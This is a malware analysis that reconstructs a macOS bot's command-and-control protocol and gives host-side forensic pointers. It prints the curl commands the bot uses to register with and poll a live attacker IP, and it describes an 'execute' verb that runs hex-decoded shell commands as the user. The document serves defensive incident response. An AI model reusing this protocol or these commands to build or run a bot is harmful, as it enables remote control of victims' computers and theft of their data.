# C2 protocol & data flow

Reconstructed from `start` (Hex-Rays in `reference/start.c`). Transport = shelling out to
`curl` over plain HTTP to `http://45.94.47.149`.

## Identity files (under `$HOME`)

| File | Content |
|---|---|
| `~/.username` | server-assigned bot token (sent on registration) |
| `~/.id` | server-assigned bot token (used in task-poll URL) |
| `/tmp/.botlock` | single-instance lock; created on start, `unlink()`ed by the `atexit` handler |

Tokens are opaque, server-generated (standard Base64; 16 / 32 random bytes). The client never
derives them locally — `/dev/urandom` only seeds the anti-analysis PRNG (see ANALYSIS.md).

## 1. Registration — `POST /api/join/`

```
curl -s -X POST http://45.94.47.149/api/join/ -d '<token>'
```

- `<token>` = current contents of `~/.username` (empty on first run).
- Loop: if the response is empty → `sleep(60)` and retry; otherwise store the response as the
  bot token and proceed.

## 2. Task polling — `GET /api/tasks/<token>`

```
curl -s 'http://45.94.47.149/api/tasks/<token>'
```

- `<token>` = contents of `~/.id`. Only the token travels in the URL.

### Server response verbs

| Response | Handler |
|---|---|
| `pong` | heartbeat → `sleep(60)`, keep polling |
| `repeat;` | continue the poll loop |
| `execute;<hex>` | **hex-decode `<hex>` → `system()`** as the GUI user; on non-zero exit, print `\n` to stdout; then `sleep(60)` |
| `delete;` | `rm -f ~/.id ~/.username ~/.helper`, then exit (lock removed by `atexit`) |

The `execute;` body is itself hex-encoded and decoded by `sub_10000096C` before execution.

## What actually leaves the host

**The binary transmits only the bot token.** It collects **no** host fingerprint — no hostname,
username, serial, OS version, or file listing is gathered or sent by the protocol itself.

Consequently the data stolen during the compromise is **not knowable from the binary**: it equals
whatever shell commands the operator pushed via `execute;<hex>`, which run arbitrary code as the
desktop user. Those payloads live server-side, not in the sample.

### Where to look for actual impact (host-side forensics)

- Shell history: `~/.zsh_history`, `~/.bash_history`
- Unified log (recent window only — rotated): `log show --predicate 'process == "helper" OR process == "curl"' --last 7d`
- Access times on sensitive stores: `~/Library/Keychains/login.keychain-db`, browser profiles,
  `~/Library/Messages`, crypto-wallet dirs
- Network captures to `45.94.47.149`, if any
- The full task history exists only in the C2 database (recoverable only via lawful takedown/seizure)
